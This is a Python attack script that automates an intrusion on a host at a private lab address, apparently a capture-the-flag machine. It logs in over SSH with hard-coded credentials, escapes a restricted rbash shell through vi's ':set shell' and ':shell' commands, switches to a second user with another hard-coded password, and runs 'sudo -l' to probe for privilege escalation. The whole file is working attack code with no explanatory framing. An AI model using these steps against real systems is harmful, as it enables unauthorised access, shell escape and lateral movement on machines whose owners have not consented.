#!/usr/bin/env python3
import time, select, paramiko

host, port = "10.0.2.8", 7744

def drain(chan, wait=1.0, label=""):
    end = time.time() + wait
    buf = b""
    while time.time() < end:
        r, _, _ = select.select([chan], [], [], 0.2)
        if r:
            try:
                d = chan.recv(65535)
            except Exception:
                break
            if not d:
                break
            buf += d
            end = time.time() + 0.4
    out = buf.decode(errors="replace")
    if label:
        print(f"\n----- {label} -----")
    print(out, end="")
    return out

c = paramiko.SSHClient()
c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect(host, port=port, username="tom", password="parturient",
          timeout=15, allow_agent=False, look_for_keys=False)
chan = c.invoke_shell(width=200, height=50)
drain(chan, 1.5, "initial rbash prompt")

chan.send("vi\n"); time.sleep(1.5); drain(chan, 1.0, "vi opened")
chan.send(":set shell=/bin/bash\n"); time.sleep(0.5)
chan.send(":shell\n"); time.sleep(1.5); drain(chan, 1.0, "after :shell (rbash escape)")

chan.send("export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; echo ESCAPED_OK; id; hostname; echo SHELL=$SHELL; echo PATH=$PATH\n")
time.sleep(1.5); drain(chan, 1.5, "escaped shell info")

chan.send("su jerry\n"); time.sleep(1.5)
drain(chan, 1.0, "su jerry prompt")
chan.send("adipiscing\n"); time.sleep(1.5); drain(chan, 1.5, "after su password")

chan.send("echo JERRY_OK; id; echo SHELL=$SHELL; echo PATH=$PATH; sudo -l\n")
time.sleep(2); drain(chan, 2.0, "jerry identity + sudo -l")

chan.send("exit\n"); time.sleep(1)
chan.send("exit\n"); time.sleep(1)
c.close()
